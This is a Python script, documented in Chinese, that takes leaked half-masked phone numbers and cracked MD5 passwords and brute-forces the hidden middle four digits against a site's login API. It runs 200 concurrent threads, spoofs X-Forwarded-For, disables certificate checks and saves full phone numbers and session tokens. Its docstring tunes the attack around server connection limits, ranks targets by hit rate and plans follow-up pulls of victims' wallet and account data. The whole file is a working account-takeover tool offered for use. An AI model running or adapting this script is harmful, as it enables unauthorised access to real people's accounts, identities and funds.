#!/usr/bin/env python3
"""打码手机解遮器（login 神谕 + 已知明文密码）

原理：列表接口给半遮手机 138****1234 + MD5 密码；MD5 打成明文后，
对中间 4 位 0000-9999 枚举走 /api/index/login，命中即得完整号 + token。

实测：200 并发单入口 ≈ 400 req/s ≈ 25 s/账号。
★ 服务端连接上限 ≈200；220 并发或双进程立刻 000 熔断。
★ 熔断是 accept 队列限制，与源 IP 无关 —— 换代理不能提速。
★ 排序按「由 combination 反算的直属下级数」：10-19 命中 73~84%，≥20 仅 29%，
  <10 与旧快照 0%；用 team_count 字段筛 = 0 命中。

目标文件 JSON: [{"uid":"123","phone":"138****1234","pw":"123456","dom":"<盘>"}]

用法:
    API_BASE=https://<host>:8088 API_SITE=<domain> \
        python3 masked_phone_login_enum.py targets.json hits.jsonl [workers]

命中后拉四件套：index / authinfo / wallet / team。
"""
import sys, os, re, json, time, concurrent.futures
import requests

requests.packages.urllib3.disable_warnings()

TF, OUT = sys.argv[1], sys.argv[2]
WORKERS = int(sys.argv[3]) if len(sys.argv) > 3 else 200
BASE = os.environ.get("API_BASE")
SITE = os.environ.get("API_SITE")
if not BASE or not SITE:
    sys.exit("set API_BASE and API_SITE")

H = {"User-Agent": "Mozilla/5.0", "X-Forwarded-For": "127.0.0.1",
     "Content-Type": "application/json"}

targets = json.load(open(TF))
done = set()
if os.path.exists(OUT):
    for line in open(OUT):
        try:
            j = json.loads(line)
            done.add((j.get("uid"), j.get("phone")))
        except Exception:
            pass


def parse(m):
    mm = re.match(r"^(\d{3})\*+(\d{4})$", (m or "").strip())
    return (mm.group(1), mm.group(2)) if mm else (None, None)


tasks = []
for t in targets:
    if (t.get("uid"), t.get("phone")) in done:
        continue
    pre, suf = parse(t.get("phone"))
    if not pre:
        continue
    for i in range(10000):
        tasks.append((pre, suf, f"{i:04d}", t))

print("targets", len(targets), "tasks", len(tasks), "workers", WORKERS, flush=True)


def one(a):
    pre, suf, mid, t = a
    phone = f"{pre}{mid}{suf}"
    try:
        r = requests.post(f"{BASE}/api/index/login",
                          json={"site": SITE, "phone": phone, "password": t["pw"]},
                          headers=H, timeout=5, verify=False)
        txt = r.text.lstrip("\ufeff")
        if '"code":1' in txt and "token" in txt:
            return {"uid": t.get("uid"), "phone": phone, "token": txt, "dom": t.get("dom")}
    except Exception:
        pass
    return None


hits = 0
t0 = time.time()
with concurrent.futures.ThreadPoolExecutor(max_workers=WORKERS) as ex, open(OUT, "a") as f:
    for i, res in enumerate(ex.map(one, tasks)):
        if res:
            hits += 1
            print("HIT", json.dumps(res, ensure_ascii=False), flush=True)
            f.write(json.dumps(res, ensure_ascii=False) + "\n")
        if i % 20000 == 0:
            print(f"{i}/{len(tasks)} hits={hits} {time.time()-t0:.0f}s", flush=True)
print("DONE hits", hits, flush=True)
